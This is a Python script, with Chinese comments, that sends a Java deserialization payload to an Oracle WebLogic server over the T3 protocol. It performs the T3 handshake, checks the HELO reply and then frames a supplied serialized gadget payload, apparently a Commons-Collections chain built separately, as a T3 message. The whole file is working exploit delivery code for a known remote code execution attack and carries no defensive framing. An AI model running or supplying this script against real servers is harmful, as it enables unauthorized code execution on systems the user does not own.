#!/usr/bin/env python3
import socket
import struct
import sys


# 这是发送给 WebLogic T3 解析器的固定协议头。
# 它不是 CC3 gadget，本身只负责让后续字节被当作 T3 消息主体处理。
T3_HEADER = bytes.fromhex(
    "016501ffffffffffffffff000000690000ea60000000184e1cac5d"
    "00dbae7b5fb5f04d7a1678d3b7d14d11bf136d6702797372007872"
    "0178720278700000000a0000000300000000000000060070707070"
    "70700000000a000000030000000000000006007006"
)


def send_payload(host, port, payload):
    # 先建立 TCP 连接，再发送最小 T3 握手。
    with socket.create_connection((host, port), timeout=10) as sock:
        handshake = (
            # 版本字符串用于告诉 WebLogic 客户端请求使用 T3 通信。
            "t3 12.2.1\n"
            # AS、HL、MS 是 T3 握手中的协议头字段。
            "AS:255\n"
            "HL:19\n"
            "MS:10000000\n"
            "\n"
        ).encode("ascii")
        sock.sendall(handshake)

        # 服务端返回 HELO，说明它识别了 T3 握手。
        response = sock.recv(4096)
        if b"HELO:" not in response:
            raise RuntimeError("target did not return a WebLogic T3 HELO")

        # 将 Java 序列化 payload 放入 T3 消息主体。
        # 前四个字节会在下面被替换为整个消息的长度。
        body = (
            b"\x00\x00\x00\x00"
            + T3_HEADER
            + bytes.fromhex("fe010000")
            + payload
        )

        # WebLogic 读取消息时需要先知道主体长度。
        body = struct.pack(">I", len(body)) + body[4:]
        sock.sendall(body)

        # 服务端触发 payload 后通常会关闭连接。
        # 这里读取剩余响应，但不把 EOF 当作 payload 失败。
        sock.settimeout(2)
        try:
            while sock.recv(4096):
                pass
        except (socket.timeout, ConnectionResetError):
            pass


if __name__ == "__main__":
    # 参数依次是目标主机、T3 端口和序列化 payload 文件。
    if len(sys.argv) != 4:
        raise SystemExit("usage: send_t3.py HOST PORT PAYLOAD")
    with open(sys.argv[3], "rb") as payload_file:
        # 发送端只负责传输已经构造好的 payload，
        # 不参与 CC3 对象图的构造。
        send_payload(sys.argv[1], int(sys.argv[2]), payload_file.read())
